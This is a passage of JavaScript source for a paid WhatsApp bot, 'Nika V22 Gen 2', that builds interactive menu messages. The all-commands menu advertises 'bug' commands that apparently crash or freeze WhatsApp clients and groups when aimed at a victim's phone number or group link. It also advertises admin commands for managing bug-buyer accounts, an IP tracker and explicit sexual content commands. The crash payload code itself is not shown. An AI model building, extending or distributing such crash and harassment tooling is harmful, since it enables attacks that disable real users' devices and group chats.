                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: fs.readFileSync("./image/musik1.mp3"),
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;

    case "ownermenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔 [夔]\`
→ .addowner
→ .delowner 
→ .addmurbug
→ .delmurbug
→ .addmurbuggc
→ .delmurbuggc
→ .self
→ .public
→ .restart
→ .testfunction`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/5869/697146154_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑩𝒖𝒈 𝑨𝒏𝒅 𝑪𝒓𝒂𝒔𝒉 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".bugmenu" },
                                                { title: "𝐅𝐮𝐧 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑭𝒖𝒏 𝑨𝒏𝒅 𝑬𝒏𝒕𝒆𝒓𝒕𝒂𝒊𝒏𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".funmenu" },
                                                { title: "𝐂𝐩𝐚𝐧𝐞𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑪𝒑𝒂𝒏𝒆𝒍 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".cpanelmenu" },
                                                { title: "𝐍𝐬𝐟𝐰 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝟏𝟖+ 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".nsfwmenu" },
                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: fs.readFileSync("./image/sawit.mp3"),
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;
    
    case "funmenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐅𝐔𝐍 𝐌𝐄𝐍𝐔 [夔]\`
→ .nika ( Ai )
→ .promote
→ .demote
→ .open
→ .close
→ .kick
→ .hidetag
→ .tagall
→ .rvo
→ .cekkhodam
→ .cekganteng
→ .cekcantik
→ .cekkontol
→ .cekidgc
→ .cekidch
→ .stiker
→ .tiktok
→ .bocilwindah
→ .brat
→ .getcode
→ .tourl
→ .trackip
→ .quotesgalau
→ .quotesmotivasi
→ .quotesbacot
→ .quotesbucin
→ .kisahnabi
→ .qc
→ .swgrup`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/5869/697146440_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑩𝒖𝒈 𝑨𝒏𝒅 𝑪𝒓𝒂𝒔𝒉 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".bugmenu" },
                                                { title: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑶𝒘𝒏𝒆𝒓 𝑩𝒐𝒕 𝑪𝒐𝒏𝒕𝒓𝒐𝒍 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".ownermenu" },
                                                { title: "𝐂𝐩𝐚𝐧𝐞𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑪𝒑𝒂𝒏𝒆𝒍 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".cpanelmenu" },
                                                { title: "𝐍𝐬𝐟𝐰 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝟏𝟖+ 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".nsfwmenu" },
                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: fs.readFileSync("./image/musik1.mp3"),
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;

case "cpanelmenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐂𝐏𝐀𝐍𝐄𝐋 𝐌𝐄𝐍𝐔 [夔]\`
→ .1gb *username*
→ .2gb *username*
→ .3gb *username*
→ .4gb *username*
→ .5gb *username*
→ .6gb *username*
→ .7gb *username*
→ .8gb *username*
→ .9gb *username*
→ .10gb *username*
→ .unli *username*
→ .cadmin *username*
→ .delpanel
→ .deladmin
→ .listpanel
→ .listadmin
→ .addres
→ .delres`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/5869/697147602_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑩𝒖𝒈 𝑨𝒏𝒅 𝑪𝒓𝒂𝒔𝒉 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".bugmenu" },
                                                { title: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑶𝒘𝒏𝒆𝒓 𝑩𝒐𝒕 𝑪𝒐𝒏𝒕𝒓𝒐𝒍 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".ownermenu" },
                                                { title: "𝐅𝐮𝐧 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑭𝒖𝒏 𝑨𝒏𝒅 𝑬𝒏𝒕𝒆𝒓𝒕𝒂𝒊𝒏𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".funmenu" },
                                                { title: "𝐍𝐬𝐟𝐰 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝟏𝟖+ 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".nsfwmenu" },
                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: fs.readFileSync("./image/sawit.mp3"),
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;

    case "nsfwmenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐍𝐒𝐅𝐖 𝐌𝐄𝐍𝐔 [夔]\`
→ .18+
→ .asupan
→ .paptt
→ .nsfw
→ .hentaineko
→ .manga
→ .cum
→ .ero
→ .gangbang
→ .foot
→ .milf
→ .pussy
→ .yuri
→ .zettai
`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/6288/702749972_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
                                    text: "𝐍𝐈𝐊𝐀 𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    url: "https://t.me/hope6166",
                                    copy_code: "𝐕𝟐𝟐 𝐆𝐄𝐍 𝟐",
                                    expiration_time: Date.now() * 999
                                },
                                bottom_sheet: {
                                    in_thread_buttons_limit: 2,
                                    divider_indices: [1, 2, 3, 4, 5],
                                    list_title: "CLICK",
                                    button_title: "© V22 GEN 2"
                                }
                            }),
                            buttons: [
                                {
                                    name: "single_select",
                                    buttonParamsJson: JSON.stringify({
                                        title: "© V22 GEN 2",
                                        sections: [{
                                            title: "List Menu",
                                            highlight_label: "𝐓𝐨𝐩 𝐅𝐞𝐚𝐭𝐮𝐫𝐞 🚀",
                                            rows: [
                                                { title: "𝐀𝐥𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑨𝒍𝒍 𝑨𝒗𝒂𝒊𝒍𝒂𝒃𝒍𝒆 𝑩𝒐𝒕 𝑪𝒐𝒎𝒎𝒂𝒏𝒅𝒔", id: ".allmenu" },
                                                { title: "𝐁𝐮𝐠 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑩𝒖𝒈 𝑨𝒏𝒅 𝑪𝒓𝒂𝒔𝒉 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".bugmenu" },
                                                { title: "𝐎𝐰𝐧𝐞𝐫 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑶𝒘𝒏𝒆𝒓 𝑩𝒐𝒕 𝑪𝒐𝒏𝒕𝒓𝒐𝒍 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".ownermenu" },
                                                { title: "𝐅𝐮𝐧 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑭𝒖𝒏 𝑨𝒏𝒅 𝑬𝒏𝒕𝒆𝒓𝒕𝒂𝒊𝒏𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".funmenu" },
                                                { title: "𝐂𝐩𝐚𝐧𝐞𝐥 𝐌𝐞𝐧𝐮", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑪𝒑𝒂𝒏𝒆𝒍 𝑴𝒂𝒏𝒂𝒈𝒆𝒎𝒆𝒏𝒕 𝑭𝒆𝒂𝒕𝒖𝒓𝒆𝒔", id: ".cpanelmenu" },
                                                { title: "𝐓𝐡𝐚𝐧𝐤𝐬 𝐓𝐨", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑻𝒉𝒆 𝑺𝒖𝒑𝒑𝒐𝒓𝒕 𝑳𝒊𝒔𝒕", id: ".tqto" },
                                                { title: "𝐒𝐜𝐫𝐢𝐩𝐭", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑺𝒄𝒓𝒊𝒑𝒕 𝑷𝒓𝒊𝒄𝒆", id: ".script" },
                                                { title: "𝐃𝐞𝐯𝐞𝐥𝐨𝐩𝐞𝐫", description: "𝑫𝒊𝒔𝒑𝒍𝒂𝒚𝒔 𝑫𝒆𝒗𝒆𝒍𝒐𝒑𝒆𝒓 𝑪𝒐𝒏𝒕𝒂𝒄𝒕", id: ".owner" }
                                            ]
                                        }]
                                    })
                                }
                            ]
                        })
                    })
                }
            }
        },
        { quoted: lol }
    );

    await depayy.relayMessage(m.chat, msg.message, { messageId: msg.key.id });

    await depayy.sendMessage(
        m.chat,
        {
            audio: fs.readFileSync("./image/sawit.mp3"),
            mimetype: "audio/mp4",
            ptt: false
        },
        { quoted: qkontak }
    );
}
break;

    case "allmenu": {
    const nowJakarta = moment().tz('Asia/Jakarta');
    await depayy.sendMessage(m.chat, { react: { text: "☀", key: m.key } });

    let teks = `\`𝗡𝗜𝗞𝗔 𝗩𝟮𝟮 𝗚𝗘𝗡 𝟮 𝗜𝗡𝗙𝗢𝗥𝗠𝗔𝗧𝗜𝗢𝗡\`
    
Hi \`${pushname}\` 👋 ${getGreeting(parseInt(nowJakarta.format('HH')))} I'm Nika, your WhatsApp assistant. I'm here to help you with various tasks and make things easier for you. Just send what you need and I'll do my best to assist you. ✨
       
⌲ \`𝐈𝐍𝐅𝐎𝐑𝐌𝐀𝐓𝐈𝐎𝐍 𝐁𝐎𝐓\`
Owner : *Depayy*
Developer : *Kelpin*
Botname : *Nika*
Version : *22 gen 2*
Bot Mode : *${depayy.public ? "Public" : "Self"}*
Your Status : *${isCreator ? "Creator 👑" : isPremium ? "Premium User 💎" : "User 😹"}*
Status Script : *Vip Buy Only!!*
TypeScript : *JavaScript*
Runtime : *${runtime(process.uptime())}*

\`[夔] 𝐏𝐑𝐈𝐕𝐀𝐓𝐄 𝐁𝐔𝐆 [夔]\`
→ .nika-crashinvis 628xxx
→ .delaymaker 628xxx
→ .nika-bulldozer 628xxx
→ .blank-nika 628xxx 
→ .nika-ios 628xxx

\`[夔] 𝐁𝐔𝐆 𝐆𝐑𝐎𝐔𝐏 [夔]\`
→ .nika-killgroup *Link Group*
→ .nika-blankgroup *Link Group*

\`[夔] 𝐎𝐖𝐍𝐄𝐑 𝐌𝐄𝐍𝐔 [夔]\`
→ .addowner
→ .delowner
→ .addmurbug
→ .delmurbug
→ .self
→ .public
→ .restart

\`[夔] 𝐅𝐔𝐍 𝐌𝐄𝐍𝐔 [夔]\`
→ .nika ( Ai )
→ .promote
→ .demote
→ .open
→ .close
→ .kick
→ .ht
→ .tagall
→ .rvo
→ .cekkhodam
→ .cekganteng
→ .cekcantik
→ .cekkontol
→ .cekidgc
→ .cekidch
→ .stiker
→ .tiktok
→ .bocilwindah
→ .brat
→ .getcode
→ .tourl
→ .trackip
→ .quotesgalau
→ .quotesmotivasi
→ .quotesbacot
→ .quotesbucin
→ .kisahnabi
→ .qc
→ .swgrup

\`[夔] 𝐂𝐏𝐀𝐍𝐄𝐋 𝐌𝐄𝐍𝐔 [夔]\`
→ .1gb *username*
→ .2gb *username*
→ .3gb *username*
→ .4gb *username*
→ .5gb *username*
→ .6gb *username*
→ .7gb *username*
→ .8gb *username*
→ .9gb *username*
→ .10gb *username*
→ .unli *username*
→ .cadmin *username*
→ .delpanel
→ .deladmin
→ .listpanel
→ .listadmin
→ .addres
→ .delres

\`[夔] 𝐍𝐒𝐅𝐖 𝐌𝐄𝐍𝐔 [夔]\`
→ .18+
→ .asupan
→ .paptt
→ .nsfw
→ .hentaineko
→ .manga
→ .cum
→ .ero
→ .gangbang
→ .foot
→ .milf
→ .pussy
→ .yuri
→ .zettai
`

    const msg = generateWAMessageFromContent(
        m.chat,
        {
            viewOnceMessage: {
                message: {
                    interactiveMessage: proto.Message.InteractiveMessage.create({
                        body: proto.Message.InteractiveMessage.Body.create({
                            text: teks
                        }),
                        footer: proto.Message.InteractiveMessage.Footer.create({
                            text: "© Kelpin"
                        }),
                        header: proto.Message.InteractiveMessage.Header.create({
                            hasMediaAttachment: true,
                            imageMessage: (
                                await prepareWAMessageMedia(
                                    { image: { url: "https://img2.pixhost.to/images/5869/697146777_depayy.jpg" } },
                                    { upload: depayy.waUploadToServer }
                                )
                            ).imageMessage
                        }),
                        contextInfo: {
                            isForwarded: true,
                            forwardingScore: 999999,
                            forwardedNewsletterMessageInfo: {
                                newsletterJid: '120363406007019063@newsletter',
                                newsletterName: '𝐊𝐄𝐋𝐏𝐈𝐍',
                                serverMessageId: 145
                            }
                        },
                        nativeFlowMessage: proto.Message.InteractiveMessage.NativeFlowMessage.create({
                            messageParamsJson: JSON.stringify({
                                limited_time_offer: {
